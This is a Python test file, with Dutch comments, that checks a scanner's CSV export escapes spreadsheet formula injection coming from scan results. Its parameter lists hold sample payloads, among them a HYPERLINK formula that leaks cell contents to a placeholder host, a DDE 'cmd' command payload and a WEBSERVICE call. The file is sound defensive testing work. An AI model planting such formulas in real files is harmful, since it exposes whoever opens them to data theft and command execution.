# =============================================================================
# tests/test_csv_injectie.py  -  CSV-injectie vanuit scaninhoud (backlog K7)
# =============================================================================
# WAT:   export._cel() maakt van elke tekst die een spreadsheet als formule leest
#        gewone tekst (met een ' vooraan): ook na witruimte of een regeleinde
#        vooraan, en de volbreedte-tekens (＝ ＋ － ＠). Getallen blijven getallen.
#        En de hele CSV: een kwaadaardige titel/hostname/bewijs uit een scan komt
#        er als tekst uit, ook met ';' en aanhalingstekens in de waarde.
# WAAROM: de klant opent de export in Excel/LibreOffice. Titel, hostname en bewijs
#        komen uit scans van doelen die zelf bepalen wat ze antwoorden.
# =============================================================================
import csv
import io

import pytest

from backend import export


@pytest.mark.parametrize("waarde", [
    "=HYPERLINK(\"http://x/?\"&A1,\"klik\")",
    "+1+1", "-2+3", "@SUM(A1)",
    "  =1+1",                     # witruimte vooraan (K7)
    "\n=cmd|' /C calc'!A0",       # regeleinde vooraan (K7)
    "\t=1", "\r=1",
    "＝1+1", "＋1", "－1", "＠SUM(A1)",   # volbreedte (K7)
])
def test_formule_wordt_tekst(waarde):
    assert export._cel(waarde) == "'" + waarde


@pytest.mark.parametrize("waarde, verwacht", [
    (None, ""), (443, "443"), (9.8, "9.8"), (-1, "-1"), (True, "True"),
    ("SMB: SMBv1 ingeschakeld", "SMB: SMBv1 ingeschakeld"),
    ("type: web | pad: /admin/", "type: web | pad: /admin/"),
    ("a=b", "a=b"),               # '=' midden in de tekst is geen formule
])
def test_gewone_waarden_ongewijzigd(waarde, verwacht):
    assert export._cel(waarde) == verwacht


def test_hele_csv_met_kwaadaardige_scaninhoud():
    rijen = [{"id": "F-1", "titel": "=WEBSERVICE(\"http://x\")", "hostname": " +evil",
              "bewijs": 'Server: "a;b"\n=1', "poort": 80, "cvss": 7.5}]
    tekst = export.naar_csv(rijen).lstrip("\ufeff")
    rij = next(csv.DictReader(io.StringIO(tekst), delimiter=";"))
    assert rij["titel"] == "'=WEBSERVICE(\"http://x\")"
    assert rij["hostname"] == "' +evil"
    assert rij["bewijs"] == 'Server: "a;b"\n=1'           # begint niet met formule: ongewijzigd
    assert rij["poort"] == "80" and rij["cvss"] == "7.5"
